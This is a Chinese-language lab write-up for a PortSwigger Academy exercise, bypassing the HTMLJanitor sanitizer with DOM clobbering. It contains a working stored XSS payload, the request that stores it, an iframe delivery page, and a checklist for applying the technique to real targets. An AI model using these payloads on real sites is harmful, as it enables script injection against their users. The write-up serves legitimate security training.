# XSS-04：DOM Clobbering 绕过 HTMLJanitor 过滤（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Clobbering DOM attributes to bypass HTML filters |
| 实例 | `0aba001503e837bc805c0364006d00a2.web-security-academy.net` |
| Exploit server | `exploit-0ad8008f03b037f780b402c20147002d.exploit-server.net` |
| 目标 | 绕过过滤器注入调用 `print()` 的向量 |
| 结果 | **Solved**（投递后 3 秒） |
| 手法 | `<form id=x tabindex=0 onfocus=print()><input id=attributes>` + iframe 补 `#x` 触发 focus |

## 一、利用链

### 1. 在博客评论里存向量

```
POST /post/comment
postId=3&name=clobber&email=c@x.local&website=https://x.local
comment=<form id=x tabindex=0 onfocus=print()><input id=attributes>
```

服务器**原样**存下这段 HTML（返回 200）。页面渲染时由客户端脚本 `loadComments('/post/comment')` 拉取评论，再交给 HTMLJanitor 过滤后插入 DOM。

### 2. exploit server 投递

```html
<iframe src=https://0aba001503e837bc805c0364006d00a2.web-security-academy.net/post?postId=3
        onload="setTimeout(()=>this.src=this.src+'#x',500)"></iframe>
```

`500ms` 是为了等评论异步渲染完，再加 fragment。

### 3. 触发

浏览器给 URL 追加 `#x` → 聚焦 `id=x` 的 `<form>`（配合 `tabindex=0`）→ `onfocus` 触发 → `print()`。

## 二、为什么 clobber 能绕过过滤器

HTMLJanitor 的过滤逻辑依赖元素自身的 `attributes` 集合：

```js
for (var i = 0; i < element.attributes.length; i++) { …白名单校验… }
```

我们的 `<input id=attributes>` 放在 `<form>` 内部，于是：

```
form.attributes  →  不再是 NamedNodeMap，而是那个 <input> 元素
form.attributes.length  →  undefined
循环一次都不执行  →  所有属性（含 onfocus）原封不动保留
```

这是 DOM clobbering 的经典形态：**用带 `id`/`name` 的子元素覆盖宿主对象上的同名 DOM 属性**。

## 三、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | 评论写入成功 | `POST /post/comment` → 200 |
| E2 | 服务端不渲染评论 | 直接 grep `/post?postId=3` 看不到 payload，评论由 `loadComments()` 异步拉取 |
| E3 | 投递载体上线 | exploit server `/exploit` 返回含 iframe 的页面 |
| E4 | 判分 | 投递 3 秒后首页 `Solved` / `Congratulations`（`runs/_data/m12_home.html`） |

## 四、可迁移到真实目标

```
① 看到客户端 HTML 净化（HTMLJanitor / DOMPurify 配置 / 自研白名单），先想 clobber
   可 clobber 的目标属性：attributes、children、length、nodeName、tagName、parentNode、firstChild
② 构造：<form id=x><input name=attributes></form>   （id 和 name 都能挂上）
   需要多个时用 <form id=x><input name=a><input name=b> 造 HTMLCollection
③ 触发交互：tabindex=0 + onfocus，配合 URL fragment（#x）或 autofocus
④ 评论/留言是异步渲染时，投递页要加 setTimeout 等渲染完成再补 fragment
⑤ 换浏览器验证：这个 lab 官方说明 Firefox 不行，Chromium 系才成立
```

## 五、教训

1. **客户端净化 ≠ 服务端净化**。评论在服务端原样落库，只在浏览器端 sanitize；只要把 sanitizer 依赖的 DOM 属性打掉，白名单就形同虚设。
2. **「响应里搜不到 payload」不代表没存进去**。这个 lab 的评论是 `loadComments()` 异步 fetch 的，服务端 HTML 里没有，直接 grep 会误判失败。
3. **触发 focus 用 `#id` + `tabindex` 比 `autofocus` 稳**，尤其配合 iframe 的 `onload` 延迟。
4. **浏览器差异要记**：官方明确 Firefox 不成立，Chromium 系才行 —— 这类依赖 DOM 属性遮蔽的 lab，换内核前别急着改 payload。
